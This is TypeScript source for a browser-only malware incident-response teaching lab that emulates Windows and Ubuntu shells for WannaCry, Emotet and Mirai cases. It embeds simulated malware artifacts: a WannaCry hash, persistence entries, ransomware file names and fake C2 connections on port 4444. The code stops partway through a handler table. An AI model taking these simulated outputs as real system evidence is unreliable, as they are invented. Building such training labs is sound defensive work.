/**
 * A small emulated lab for the malware cases: one Windows machine (PowerShell and Command Prompt share it) and one Ubuntu machine.
 * It is a teaching simulation. Nothing runs and nothing leaves the browser, but the state is real inside the lab: stop a service and it
 * stays stopped, block a port and the scan changes, delete a Run key and the next query no longer lists it.
 */
import type { Line, Tone } from "./devices";
import { docFor, manPage, shortHelp } from "./labdocs";
import type { Sh } from "./malwareCase";

const L = (t: string, tone?: Tone): Line => ({ t, tone });
const bad = (t: string): Line => L(t, "crit");
export interface Detection { name: string; signature: string; sha256: string }
export interface Out { lines: Line[]; clear?: boolean; unknown?: boolean; ok?: boolean; detections?: Detection[] }
type H = (a: string[], w: World) => Line[] | Out;

interface F { hash: string; size: number; sig?: string; text?: string }
interface Svc { name: string; disp: string; running: boolean }
interface Proc { name: string; pid: number; cpu: number }
export interface World {
  caseId: string;
  /** things the analyst has done that the world itself does not show (hashed a file, ran a clean scan); the objectives read them */
  flags: Record<string, boolean>;
  win: { cwd: string; adapter: boolean; fw: { name: string; dir: string; port: string }[]; svcs: Svc[]; procs: Proc[]; smb1: boolean; hotfix: string[]; run: Record<string, string>; tasks: { name: string; run: string }[]; shadows: number; wncry: number; threats: string[]; telnetClient: boolean; asr: boolean; macroBlock: boolean; files: Record<string, F> };
  lin: { cwd: string; link: boolean; ufw: boolean; ufwRules: string[]; ipt: string[]; telnet: boolean; bot: boolean; upgraded: boolean; clam: boolean; smbMin: string; files: Record<string, F> };
}

const WANNA = "24d004a104d4d54034dbcffc2a4b19a11f39008a575aa614ea04703480b1022c";
function fakeHash(s: string): string { let h = 2166136261, out = ""; for (let i = 0; out.length < 64; i++) { h ^= s.charCodeAt(i % s.length) + i; h = Math.imul(h, 16777619) >>> 0; out += h.toString(16).padStart(8, "0"); } return out.slice(0, 64); }
const ip = (i: number) => `${(i * 37) % 200 + 20}.${(i * 91) % 250 + 3}.${(i * 53) % 250 + 3}.${(i * 17) % 250 + 2}`;
const EICAR: F = { hash: "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f", size: 68, sig: "Eicar-Test-Signature" };

export function newWorld(caseId: string): World {
  const wan = caseId === "wannacry", emo = caseId === "emotet", mir = caseId === "mirai", gen = caseId === "other";
  const sample: F = { hash: wan ? WANNA : fakeHash(`${caseId}-sample`), size: 3723264, sig: wan ? "Lab.Simulated.WannaCry" : undefined };
  const base = (n: string, size = 4096): F => ({ hash: fakeHash(`${caseId}-${n}`), size });
  const wfiles: Record<string, F> = {
    "c:/users/analyst/sample.exe": sample, "c:/users/analyst/suspect-file": gen ? { ...base("suspect"), sig: "Lab.Simulated.Trojan" } : base("suspect"),
    "c:/users/analyst/invoice.doc": emo ? { ...base("invoice", 88064), sig: "Lab.Simulated.Emotet" } : base("invoice", 88064), "c:/users/analyst/firmware.bin": base("firmware", 8388608), "c:/users/analyst/backup.zip": base("backup", 734003200),
    "c:/users/analyst/demo-samples/eicar-test.txt": EICAR,
  };
  const lfiles: Record<string, F> = {
    "/home/analyst/sample.exe": sample, "/home/analyst/suspect-file": gen ? { ...base("suspect"), sig: "Lab.Simulated.Trojan" } : base("suspect"),
    "/home/analyst/invoice.doc": emo ? { ...base("invoice", 88064), sig: "Lab.Simulated.Emotet" } : base("invoice", 88064), "/home/analyst/firmware.bin": base("firmware", 8388608), "/home/analyst/backup.zip": base("backup", 734003200),
    "/home/analyst/backup-manifest.sha256": { hash: fakeHash("manifest"), size: 98, text: "ok" }, "/home/analyst/Downloads/invoice.doc": emo ? { ...base("invoice", 88064), sig: "Lab.Simulated.Emotet" } : base("invoice", 88064),
    "/mnt/evidence/disk.img": { ...sample }, "/home/analyst/demo-samples/eicar-test.txt": EICAR, "/etc/samba/smb.conf": { hash: fakeHash("smb"), size: 1210, text: wan ? "[global]\n   workgroup = LAB\n   min protocol = NT1\n" : "[global]\n   workgroup = LAB\n   server min protocol = SMB2\n" },
    "/var/log/auth.log": { hash: fakeHash("auth"), size: 5120, text: "" },
  };
  return {
    caseId,
    flags: {},
    win: {
      cwd: "C:\\Users\\analyst", adapter: true, fw: [], smb1: wan, hotfix: wan ? [] : ["KB5034441", "KB4012215"], shadows: wan ? 0 : 3, wncry: wan ? 700 : 0, telnetClient: mir, asr: false, macroBlock: false, files: wfiles,
      threats: wan ? ["Ransom:Win32/WannaCrypt.A"] : emo ? ["Trojan:Win32/Emotet.PA!MTB"] : [],
      svcs: [{ name: "EventLog", disp: "Windows Event Log", running: true }, { name: "Dnscache", disp: "DNS Client", running: true }, { name: "LanmanServer", disp: "Server", running: true }, { name: "Spooler", disp: "Print Spooler", running: true }, { name: "WinDefend", disp: "Microsoft Defender Antivirus Service", running: true }, ...(wan ? [{ name: "mssecsvc2.0", disp: "Microsoft Security Center (2.0) Service", running: true }] : [])],
      procs: [{ name: "System", pid: 4, cpu: 12.4 }, { name: "explorer", pid: 5120, cpu: 88.1 }, { name: "chrome", pid: 7420, cpu: 61.9 }, ...(wan ? [{ name: "tasksche", pid: 4312, cpu: 402.6 }] : []), ...(emo ? [{ name: "ghtr", pid: 6644, cpu: 91.3 }] : []), ...(gen ? [{ name: "svch0st", pid: 6012, cpu: 780.2 }] : [])],
      run: emo ? { a3f9kd2: "C:\\Users\\analyst\\AppData\\Local\\a3f9kd2\\ghtr.exe", OneDrive: "\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background" } : { OneDrive: "\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background" },
      tasks: emo ? [{ name: "\\WinSvcUpdate7", run: "C:\\Users\\analyst\\AppData\\Local\\a3f9kd2\\ghtr.exe" }, { name: "\\GoogleUpdateTaskMachineUA", run: "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe /ua" }] : [{ name: "\\GoogleUpdateTaskMachineUA", run: "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe /ua" }],
    },
    lin: { cwd: "/home/analyst", link: true, ufw: false, ufwRules: [], ipt: [], telnet: mir, bot: mir, upgraded: false, clam: false, smbMin: wan ? "NT1" : "SMB2", files: lfiles },
  };
}

/* ---------------------------------------------------------------------- helpers */
export function tokens(s: string): string[] {
  const out: string[] = []; let cur = "", q = "", has = false;
  for (const ch of s) {
    if (q) { if (ch === q) q = ""; else cur += ch; continue; }
    if (ch === '"' || ch === "'") { q = ch; has = true; continue; }
    if (/\s/.test(ch)) { if (cur || has) { out.push(cur); cur = ""; has = false; } continue; }
    cur += ch;
  }
  if (cur || has) out.push(cur);
  return out;
}
const has = (a: string[], ...n: string[]) => a.some((x) => n.includes(x.toLowerCase()));
const val = (a: string[], ...n: string[]) => { const i = a.findIndex((x) => n.includes(x.toLowerCase())); return i >= 0 ? a[i + 1] : undefined; };
const norm = (p: string) => p.replace(/\\/g, "/").replace(/\/+/g, "/").toLowerCase();
const winAbs = (cwd: string, p: string) => { const s = p.replace(/^\.[\\/]/, ""); const abs = /^[a-z]:/i.test(s) ? s : `${cwd}\\${s}`; return norm(abs).replace(/\/$/, ""); };
const linAbs = (cwd: string, p: string) => { let s = p.startsWith("~") ? `/home/analyst${p.slice(1)}` : p.startsWith("/") ? p : `${cwd}/${p.replace(/^\.\//, "")}`; const parts: string[] = []; for (const x of s.split("/")) { if (x === "..") parts.pop(); else if (x && x !== ".") parts.push(x); } s = `/${parts.join("/")}`; return s; };
const table = (rows: string[][], gap = 2): Line[] => { const w = rows[0].map((_, c) => Math.max(...rows.map((r) => (r[c] ?? "").length))); return rows.map((r) => L(r.map((x, c) => (c === r.length - 1 ? x : x.padEnd(w[c] + gap))).join(""))); };
/** Notes that a file was hashed rather than run, which is the right way to treat a suspect file. */
function seen(w: World, path: string): void {
  const p = path.toLowerCase();
  w.flags.hashed = true;
  if (p.includes("invoice")) w.flags.hashedInvoice = true;
  if (p.includes("backup")) w.flags.backupChecked = true;
}
const mb = (n: number) => (n / 1048576).toFixed(2);
const summary = (files: number, infected: number, bytes: number): Line[] => [L(""), L("----------- SCAN SUMMARY -----------"), L("Known viruses: 8707299"), L("Engine version: 1.0.5"), L("Scanned directories: 1"), L(`Scanned files: ${files}`), L(`Infected files: ${infected}`, infected ? "crit" : "ok"), L(`Data scanned: ${mb(bytes)} MB`), L("Time: 0.412 sec (0 m 0 s)")];

/* ---------------------------------------------------------------------- shared pieces */
const HELP: Record<string, string> = {
  "Get-Service": "Get-Service [[-Name] <name>]", "Stop-Service": "Stop-Service -Name <name> [-Force]", "Get-Process": "Get-Process [[-Name] <name>]", "Stop-Process": "Stop-Process (-Name <name> | -Id <pid>) [-Force]",
  "Get-NetTCPConnection": "Get-NetTCPConnection [-State Established|Listen|SynSent] [-LocalPort <n>]", "Get-FileHash": "Get-FileHash <path> [-Algorithm SHA256|SHA1|MD5]", "Get-ChildItem": "Get-ChildItem [<path>] [-Recurse] [-Filter <pattern>]  (aliases: ls, dir, gci)",
  "Disable-NetAdapter": "Disable-NetAdapter -Name <name> [-Confirm:$false]", "Enable-NetAdapter": "Enable-NetAdapter -Name <name>", "Get-NetAdapter": "Get-NetAdapter", "New-NetFirewallRule": "New-NetFirewallRule -DisplayName <n> -Direction Inbound|Outbound -Protocol TCP -LocalPort|-RemotePort <ports> -Action Block|Allow",
  "Get-NetFirewallRule": "Get-NetFirewallRule", "Get-SmbServerConfiguration": "Get-SmbServerConfiguration", "Set-SmbServerConfiguration": "Set-SmbServerConfiguration -EnableSMB1Protocol $true|$false [-Force]", "Get-HotFix": "Get-HotFix [-Id <KB,KB>]", "Start-MpScan": "Start-MpScan -ScanType QuickScan|FullScan", "Get-MpThreatDetection": "Get-MpThreatDetection",
  "Test-NetConnection": "Test-NetConnection <host> -Port <n>", "Get-ItemProperty": "Get-ItemProperty <registry path>", "Get-ScheduledTask": "Get-ScheduledTask [| Where-Object {...}]", "Get-WinEvent": "Get-WinEvent -FilterHashtable @{LogName=..; Id=..} [-MaxEvents <n>]",
  "Disable-WindowsOptionalFeature": "Disable-WindowsOptionalFeature -Online -FeatureName <name>", "Set-MpPreference": "Set-MpPreference -AttackSurfaceReductionRules_Ids <guid> -AttackSurfaceReductionRules_Actions Enabled",
  sc: "sc query|qc|stop|delete <service>", tasklist: "tasklist [/v] [/fi <filter>]", taskkill: "taskkill /F (/IM <image> | /PID <pid>)", netstat: "netstat [-a] [-n] [-o] [-b]", netsh: "netsh interface set interface <name> enable|disable   |   netsh advfirewall firewall add|show rule ...",
  reg: "reg query|add|delete <key> [/v <name>] [/t <type>] [/d <data>] [/f]", schtasks: "schtasks /query [/fo LIST|TABLE] [/v]   |   schtasks /delete /tn <name> /f", certutil: "certutil -hashfile <file> [MD5|SHA1|SHA256]", dir: "dir [<path>] [/s] [/b]", systeminfo: "systeminfo", net: "net use [* /delete /y]   |   net user <name> *", dism: "dism /online /Disable-Feature /FeatureName:<name>",
  vssadmin: "vssadmin list shadows", wevtutil: "wevtutil qe <log> [/q:<xpath>] [/c:<n>] [/f:text]", findstr: "findstr [/i] [/r] [/b] [/c:\"text\"] <terms>", ipconfig: "ipconfig [/all]", ping: "ping [-n <count>] <host>",
  sha256sum: "sha256sum [-c <file>] <file>...", md5sum: "md5sum <file>...", clamscan: "clamscan [-r] [--infected] [--remove[=yes|no]] <path>", freshclam: "freshclam", nmap: "nmap [-p <ports>] [--open] [-sV] [--script <name>] <target>", ss: "ss [-t] [-u] [-l] [-n] [-p] [-a]", ip: "ip a|addr   |   ip link set <if> up|down",
  ufw: "ufw status|enable|deny <port/proto>|allow <port/proto>|default deny incoming", iptables: "iptables -L [-n] | -I <chain> ... | -A <chain> -p tcp -m multiport --dports a,b -j DROP", systemctl: "systemctl status|stop|disable [--now] <unit>", tcpdump: "tcpdump [-nn] [-c <count>] [-i <if>] [<filter>]",
  apt: "apt update|upgrade [-y]|install -y <pkg>|list --upgradable", grep: "grep [-i] [-v] [-n] <text> [file]", ls: "ls [-l] [-a] [<path>]", cat: "cat <file>", cd: "cd <dir>", man: "man <command>", "Get-Help": "Get-Help <command>", "Install-WindowsUpdate": "Install-WindowsUpdate -KBArticleID <KB> -AcceptAll", python: "python tools/make_demo_samples.py <folder>", ps: "ps aux", last: "last [-a]", df: "df [-h]", uname: "uname [-a]", reboot: "reboot",
};
const rawUsage = (name: string): string | null => { const k = Object.keys(HELP).find((x) => x.toLowerCase() === name.toLowerCase()); return k ? HELP[k] : null; };
const usage = (name: string): Line[] | null => { const k = Object.keys(HELP).find((x) => x.toLowerCase() === name.toLowerCase()); return k ? [L(`usage: ${HELP[k]}`, "dim")] : null; };

/* ---------------------------------------------------------------------- Windows (cmd and PowerShell native tools) */
const svcLines = (s: Svc): Line[] => [L(`SERVICE_NAME: ${s.name}`), L("        TYPE               : 10  WIN32_OWN_PROCESS"), L(`        STATE              : ${s.running ? "4  RUNNING" : "1  STOPPED"}`), ...(s.running ? [L("                                (STOPPABLE, NOT_PAUSABLE, ACCEPTS_SHUTDOWN)")] : []), L("        WIN32_EXIT_CODE    : 0  (0x0)"), L("        SERVICE_EXIT_CODE  : 0  (0x0)"), L("        CHECKPOINT         : 0x0"), L("        WAIT_HINT          : 0x0")];
const noSvc = (): Out => ({ lines: [bad("[SC] EnumQueryServicesStatus:OpenService FAILED 1060:"), L(""), bad("The specified service does not exist as an installed service.")], ok: false });
const conns = (w: World): string[][] => {
  const out: string[][] = [["TCP", "0.0.0.0:135", "0.0.0.0:0", "LISTENING", "1032"], ["TCP", "0.0.0.0:445", "0.0.0.0:0", "LISTENING", "4"], ["TCP", "10.0.0.15:49702", "142.250.77.110:443", "ESTABLISHED", "7420"]];
  if (w.win.adapter && w.win.procs.some((p) => p.name === "tasksche")) for (let i = 0; i < 6; i++) out.push(["TCP", `10.0.0.15:${49820 + i}`, `${ip(i + 3)}:445`, "SYN_SENT", "4312"]);
  if (w.win.adapter && w.win.procs.some((p) => p.name === "svch0st")) out.push(["TCP", "10.0.0.15:50110", "203.0.113.7:4444", "ESTABLISHED", "6012"]);
  if (w.win.adapter && w.win.procs.some((p) => p.name === "ghtr")) out.push(["TCP", "10.0.0.15:50210", "198.51.100.21:8080", "ESTABLISHED", "6644"]);
  return out;
};
const dirOf = (w: World, p: string): string[] => Object.keys(w.win.files).filter((k) => k.startsWith(`${winAbs(w.win.cwd, p).replace(/\/$/, "")}/`));
const wncryList = (w: World): string[] => Array.from({ length: w.win.wncry }, (_, i) => `D:\\PatientScans\\study_${String(i).padStart(4, "0")}.dcm.WNCRY`);

const NATIVE: Record<string, H> = {
  hostname: () => [L("WIN-LAB")], whoami: () => [L("win-lab\\analyst")], ipconfig: (_, w) => [L(""), L("Windows IP Configuration"), L(""), L("Ethernet adapter Ethernet:"), L(""), ...(w.win.adapter ? [L("   IPv4 Address. . . . . . . . . . . : 10.0.0.15"), L("   Subnet Mask . . . . . . . . . . . : 255.255.255.0"), L("   Default Gateway . . . . . . . . . : 10.0.0.1")] : [L("   Media State . . . . . . . . . . . : Media disconnected")])],
  ping: (a, w) => (w.win.adapter ? [L(`Pinging ${a.filter((x) => !x.startsWith("-"))[0] ?? "10.0.0.1"} with 32 bytes of data:`), L("Reply from 10.0.0.1: bytes=32 time<1ms TTL=64"), L("Reply from 10.0.0.1: bytes=32 time<1ms TTL=64")] : [bad("PING: transmit failed. General failure.")]),
  sc: (a, w) => {
    const sub = (a[0] ?? "").toLowerCase(), name = a[1]; const s = w.win.svcs.find((x) => x.name.toLowerCase() === (name ?? "").toLowerCase());
    if (!sub) return usage("sc") ?? [];
    if (!s) return noSvc();
    if (sub === "query") return svcLines(s);
    if (sub === "qc") return [L(`[SC] QueryServiceConfig SUCCESS`), L(""), L(`SERVICE_NAME: ${s.name}`), L("        START_TYPE         : 2   AUTO_START"), L(`        BINARY_PATH_NAME   : ${s.name === "mssecsvc2.0" ? "C:\\Windows\\mssecsvc.exe -m security" : "C:\\Windows\\System32\\svchost.exe"}`), L(`        DISPLAY_NAME       : ${s.disp}`)];
    if (sub === "stop") { if (!s.running) return { lines: [bad("[SC] ControlService FAILED 1062:"), L(""), bad("The service has not been started.")], ok: false }; s.running = false; return svcLines(s); }
    if (sub === "delete") { w.win.svcs = w.win.svcs.filter((x) => x !== s); return [L("[SC] DeleteService SUCCESS", "ok")]; }
    return usage("sc") ?? [];
  },
  tasklist: (_, w) => [...table([["Image Name", "PID", "Session Name", "Mem Usage"], ["==========", "===", "============", "========"], ...w.win.procs.map((p) => [`${p.name}.exe`, String(p.pid), "Console", `${(p.cpu * 90).toFixed(0)} K`])])],
  taskkill: (a, w) => {
    const im = val(a, "/im"), pid = val(a, "/pid"); const hit = w.win.procs.filter((p) => (im && `${p.name}.exe`.toLowerCase() === im.toLowerCase()) || (pid && String(p.pid) === pid));
    if (!im && !pid) return usage("taskkill") ?? [];
    if (!hit.length) return { lines: [bad(`ERROR: The process "${im ?? pid}" not found.`)], ok: false };
    w.win.procs = w.win.procs.filter((p) => !hit.includes(p));
    return hit.map((p) => L(`SUCCESS: The process "${p.name}.exe" with PID ${p.pid} has been terminated.`, "ok"));
  },
  netstat: (a, w) => [L(""), L("Active Connections"), L(""), ...table([["  Proto", "Local Address", "Foreign Address", "State", ...(has(a, "-ano", "-o", "-aon") ? ["PID"] : [])], ...conns(w).map((c) => ["  " + c[0], c[1], c[2], c[3], ...(has(a, "-ano", "-o", "-aon") ? [c[4]] : [])])])],
  netsh: (a, w) => {
    const j = a.join(" ").toLowerCase();
    if (j.startsWith("interface set interface")) { w.win.adapter = !j.includes("disable"); return []; }
    if (j.startsWith("advfirewall firewall add rule")) { w.win.fw.push({ name: val(a, "name=") ?? a.find((x) => x.toLowerCase().startsWith("name="))?.slice(5) ?? "rule", dir: j.includes("dir=out") ? "Out" : "In", port: (j.match(/(?:local|remote)port=([\d,]+)/)?.[1]) ?? "" }); return [L("Ok.", "ok")]; }
    if (j.startsWith("advfirewall firewall show rule")) return w.win.fw.length ? w.win.fw.flatMap((r) => [L(`Rule Name:  ${r.name}`), L(`Direction:  ${r.dir}`), L(`LocalPort:  ${r.port}`), L("Action:     Block"), L("")]) : [L("No rules match the specified criteria.")];
    return usage("netsh") ?? [];
  },
  reg: (a, w) => {
    const sub = (a[0] ?? "").toLowerCase(), key = (a[1] ?? "").toLowerCase(), name = val(a, "/v");
    if (sub === "query") {
      if (!key.includes("\\run")) return { lines: [bad("ERROR: The system was unable to find the specified registry key or value.")], ok: false };
      return [L(""), L(`${a[1]}`), ...Object.entries(w.win.run).map(([k, v]) => L(`    ${k}    REG_SZ    ${v}`)), L("")];
    }
    if (sub === "delete") { if (key.includes("\\run") && name && name in w.win.run) { delete w.win.run[name]; return [L("The operation completed successfully.", "ok")]; } return { lines: [bad("ERROR: The system was unable to find the specified registry key or value.")], ok: false }; }
    if (sub === "add") { if (name === "blockcontentexecutionfrominternet") w.win.macroBlock = true; if (name === "SMB1") w.win.smb1 = false; return [L("The operation completed successfully.", "ok")]; }
    return usage("reg") ?? [];
  },
  schtasks: (a, w) => {
    const sub = (a[0] ?? "").toLowerCase();
    if (sub === "/query") return has(a, "/v") || val(a, "/fo")?.toLowerCase() === "list" ? w.win.tasks.flatMap((t) => [L(`TaskName:      ${t.name}`), L(`Task To Run:   ${t.run}`), L("Status:        Ready"), L("")]) : table([["TaskName", "Next Run Time", "Status"], ["========", "=============", "======"], ...w.win.tasks.map((t) => [t.name, "N/A", "Ready"])]);
    if (sub === "/delete") { const n = (val(a, "/tn") ?? "").replace(/^\\/, "").toLowerCase(); const t = w.win.tasks.find((x) => x.name.replace(/^\\/, "").toLowerCase() === n); if (!t) return { lines: [bad("ERROR: The system cannot find the file specified.")], ok: false }; w.win.tasks = w.win.tasks.filter((x) => x !== t); return [L(`SUCCESS: The scheduled task "${t.name.replace(/^\\/, "")}" was successfully deleted.`, "ok")]; }
    return usage("schtasks") ?? [];
  },
  certutil: (a, w) => {
    if ((a[0] ?? "").toLowerCase() !== "-hashfile") return usage("certutil") ?? [];
    const f = w.win.files[winAbs(w.win.cwd, a[1] ?? "")]; const alg = (a[2] ?? "SHA1").toUpperCase();
    if (f) seen(w, a[1] ?? "");
    if (!f) return { lines: [bad(`CertUtil: -hashfile command FAILED: 0x80070002 (WIN32: 2 ERROR_FILE_NOT_FOUND)`)], ok: false };
    return [L(`${alg} hash of ${a[1]}:`), L(alg === "SHA256" ? f.hash : f.hash.slice(0, alg === "MD5" ? 32 : 40)), L("CertUtil: -hashfile command completed successfully.")];
  },
  dir: (a, w) => {
    const target = a.find((x) => !x.startsWith("/")) ?? ".", rec = has(a, "/s"), bare = has(a, "/b");
    const m = /\*\.(\w+)$/i.exec(target); let list: string[];
    if (m && m[1].toLowerCase() === "wncry") list = wncryList(w); else list = dirOf(w, m ? target.replace(/\\?\*\.\w+$/, "") : target).map((k) => k.replace(/^c:/, "C:").replace(/\//g, "\\"));
    if (!rec && !m) list = list.filter((p) => p.split("\\").length <= (target === "." ? w.win.cwd.split("\\").length + 1 : 99));
    if (!list.length) return { lines: [bad("File Not Found")], ok: false };
    return bare ? list.map((p) => L(p)) : [L(` Directory of ${w.win.cwd}`), L(""), ...list.slice(0, 20).map((p) => L(`11/06/2026  02:14 AM    ${p}`))];
  },
  systeminfo: (_, w) => { w.flags.patchChecked = true; return [L("Host Name:                 WIN-LAB"), L("OS Name:                   Microsoft Windows 10 Pro"), L("Hotfix(s):                " + (w.win.hotfix.length ? `${w.win.hotfix.length} Hotfix(s) Installed.` : "N/A")), ...w.win.hotfix.map((h, i) => L(`                           [${String(i + 1).padStart(2, "0")}]: ${h}`))]; },
  net: (a, w) => { const s = (a[0] ?? "").toLowerCase(); if (s === "use") return [L("There are no entries in the list.")]; if (s === "user") return [L("Enter the new password for the user: ********", "dim"), L("The command completed successfully.", "ok")]; void w; return usage("net") ?? []; },
  dism: (a, w) => { const j = a.join(" ").toLowerCase(); if (j.includes("telnetclient")) w.win.telnetClient = false; return [L("Deployment Image Servicing and Management tool"), L(""), L("Disabling feature(s)"), L("[==========================100.0%==========================]"), L("The operation completed successfully.", "ok")]; },
  vssadmin: (a, w) => (has(a, "list") ? (w.win.shadows ? Array.from({ length: w.win.shadows }, (_, i) => L(`Contents of shadow copy set ID: {${fakeHash(String(i)).slice(0, 8)}-lab}`)) : [bad("No items found that satisfy the query.")]) : usage("vssadmin") ?? []),
  wevtutil: (_, w) => (w.caseId === "wannacry" ? [L("Event[0]:"), L("  Log Name: System"), L("  Source: Service Control Manager"), L("  Event ID: 7045"), L("  Message: A service was installed in the system.  Service Name: mssecsvc2.0", "warn")] : [L("Event[0]:"), L("  Log Name: System"), L("  Source: Service Control Manager"), L("  Event ID: 7045"), L("  Message: A service was installed in the system.  Service Name: Print Spooler")]),
  python: (a, w) => { if (!a.join(" ").includes("make_demo_samples")) return [L("Python 3.12.4")]; w.flags.madeSamples = true; w.win.files["c:/users/analyst/demo-samples/eicar-test.txt"] = EICAR; w.lin.files["/home/analyst/demo-samples/eicar-test.txt"] = EICAR; return [L(`Wrote 3 inert samples to ${a[a.length - 1]}`)]; },
  "clamscan.exe": (a, w) => clam(a, w.win.files, (p) => winAbs(w.win.cwd, p), w.flags),
};
NATIVE.clamscan = NATIVE["clamscan.exe"];
function clam(a: string[], files: Record<string, F>, abs: (p: string) => string, flags: Record<string, boolean>): Out {
  const t = [...a].reverse().find((x) => !x.startsWith("-")); if (!t) return { lines: usage("clamscan") ?? [] };
  const root = abs(t); const hit = Object.entries(files).filter(([k]) => k === root || k.startsWith(`${root}/`));
  if (!hit.length) return { lines: [bad(`${t}: No such file or directory. ERROR`)], ok: false };
  const inf = hit.filter(([, f]) => f.sig); if (!inf.length) flags.scanClean = true; const showAll = !has(a, "--infected", "-i");
  const removing = has(a, "--remove") || a.some((x) => x === "--remove=yes");
  const sep = t.includes("\\") ? "\\" : "/";
  const show = (k: string) => (k === root ? t : `${t.replace(/[\\/]$/, "")}${sep}${k.slice(root.length + 1).replace(/\//g, sep)}`);
  const detections: Detection[] = inf.map(([k, f]) => ({ name: k.split("/").pop() ?? k, signature: f.sig as string, sha256: f.hash }));
  return { detections, lines: [...hit.filter(([, f]) => showAll || f.sig).map(([k, f]) => L(`${show(k)}: ${f.sig ? `${f.sig} FOUND` : "OK"}${removing && f.sig ? " (removed)" : ""}`, f.sig ? "crit" : "ok")), ...summary(hit.length, inf.length, hit.reduce((s, [, f]) => s + f.size, 0))] };
}

/* ---------------------------------------------------------------------- PowerShell cmdlets */
const arg = (a: string[], ...n: string[]) => val(a, ...n.map((x) => x.toLowerCase()));
const PS: Record<string, H> = {
  "get-service": (a, w) => { const n = arg(a, "-name") ?? a.find((x) => !x.startsWith("-")); const list = n ? w.win.svcs.filter((s) => s.name.toLowerCase() === n.toLowerCase()) : w.win.svcs; if (n && !list.length) return { lines: [bad(`Get-Service : Cannot find any service with service name '${n}'.`)], ok: false }; return table([["Status", "Name", "DisplayName"], ["------", "----", "-----------"], ...list.map((s) => [s.running ? "Running" : "Stopped", s.name, s.disp])], 3); },
  "stop-service": (a, w) => { const n = arg(a, "-name") ?? a[0]; const s = w.win.svcs.find((x) => x.name.toLowerCase() === (n ?? "").toLowerCase()); if (!s) return { lines: [bad(`Stop-Service : Cannot find any service with service name '${n}'.`)], ok: false }; s.running = false; return []; },
  "get-process": (a, w) => { const n = arg(a, "-name") ?? a.find((x) => !x.startsWith("-")); const list = n ? w.win.procs.filter((p) => p.name.toLowerCase() === n.toLowerCase()) : w.win.procs; if (n && !list.length) return { lines: [bad(`Get-Process : Cannot find a process with the name "${n}". Verify the process name and call the cmdlet again.`)], ok: false }; return table([["Handles", "NPM(K)", "PM(K)", "WS(K)", "CPU(s)", "Id", "SI", "ProcessName"], ["-------", "------", "-----", "-----", "------", "--", "--", "-----------"], ...list.map((p) => [String(Math.round(p.cpu * 3)), "12", String(Math.round(p.cpu * 40)), String(Math.round(p.cpu * 90)), p.cpu.toFixed(2), String(p.pid), "1", p.name])], 2); },
  "stop-process": (a, w) => { const n = arg(a, "-name"), id = arg(a, "-id"); const hit = w.win.procs.filter((p) => (n && p.name.toLowerCase() === n.toLowerCase()) || (id && String(p.pid) === id)); if (!hit.length) return { lines: [bad(`Stop-Process : Cannot find a process with the name "${n ?? id}".`)], ok: false }; w.win.procs = w.win.procs.filter((p) => !hit.includes(p)); return []; },
  "get-nettcpconnection": (a, w) => { const st = (arg(a, "-state") ?? "").toLowerCase(); const rows = conns(w).filter((c) => !st || c[3].replace("_", "").toLowerCase() === st.replace("_", "")); return table([["LocalAddress", "LocalPort", "RemoteAddress", "RemotePort", "State", "OwningProcess"], ["------------", "---------", "-------------", "----------", "-----", "-------------"], ...rows.map((c) => { const [la, lp] = c[1].split(":"), [ra, rp] = c[2].split(":"); return [la, lp, ra, rp, c[3] === "ESTABLISHED" ? "Established" : c[3] === "LISTENING" ? "Listen" : "SynSent", c[4]]; })], 2); },
  "get-filehash": (a, w) => { const p = a.find((x) => !x.startsWith("-")) ?? ""; const f = w.win.files[winAbs(w.win.cwd, p)]; const alg = (arg(a, "-algorithm") ?? "SHA256").toUpperCase(); if (f) seen(w, p); if (!f) return { lines: [bad(`Get-FileHash : Cannot find path '${p}' because it does not exist.`)], ok: false }; return [L(""), ...table([["Algorithm", "Hash", "Path"], ["---------", "----", "----"], [alg, (alg === "SHA256" ? f.hash : f.hash.slice(0, alg === "MD5" ? 32 : 40)).toUpperCase(), `${w.win.cwd}\\${p.replace(/^\.\\/, "")}`]], 2)]; },
  "get-childitem": (a, w) => { const filt = arg(a, "-filter"); const ext = /\*\.(\w+)/i.exec(filt ?? "")?.[1]?.toLowerCase(); if (ext === "wncry") return table([["Mode", "Name"], ["----", "----"], ...wncryList(w).map((p) => ["-a----", p.split("\\").pop() as string])], 3); const list = dirOf(w, a.find((x) => !x.startsWith("-")) ?? ".").map((k) => k.split("/").pop() as string); return list.length ? table([["Mode", "Name"], ["----", "----"], ...list.map((n) => ["-a----", n])], 3) : []; },
  "disable-netadapter": (a, w) => { if (!arg(a, "-name")) return usage("Disable-NetAdapter") ?? []; w.win.adapter = false; return []; },
  "enable-netadapter": (_, w) => { w.win.adapter = true; return []; },
  "get-netadapter": (_, w) => table([["Name", "InterfaceDescription", "Status", "LinkSpeed"], ["----", "--------------------", "------", "---------"], ["Ethernet", "Intel(R) Ethernet Connection", w.win.adapter ? "Up" : "Disabled", w.win.adapter ? "1 Gbps" : "0 bps"]], 3),
  "new-netfirewallrule": (a, w) => { const n = arg(a, "-displayname") ?? "rule"; const port = arg(a, "-localport") ?? arg(a, "-remoteport") ?? ""; w.win.fw.push({ name: n, dir: (arg(a, "-direction") ?? "Inbound").startsWith("O") ? "Out" : "In", port }); return [L(`Name                  : {${fakeHash(n).slice(0, 8)}-lab}`), L(`DisplayName           : ${n}`), L(`Enabled               : True`), L(`Direction             : ${arg(a, "-direction") ?? "Inbound"}`), L(`Action                : ${arg(a, "-action") ?? "Allow"}`)]; },
  "get-netfirewallrule": (_, w) => (w.win.fw.length ? w.win.fw.flatMap((r) => [L(`DisplayName : ${r.name}`), L(`Direction   : ${r.dir === "In" ? "Inbound" : "Outbound"}`), L("")]) : [L("(no rules)", "dim")]),
  "get-smbserverconfiguration": (_, w) => [L(`AnnounceServer                  : False`), L(`EnableSMB1Protocol              : ${w.win.smb1 ? "True" : "False"}`, w.win.smb1 ? "crit" : "ok"), L("EnableSMB2Protocol              : True")],
  "set-smbserverconfiguration": (a, w) => { if (a.some((x) => /enablesmb1protocol/i.test(x))) w.win.smb1 = a.join(" ").toLowerCase().includes("$true"); return []; },
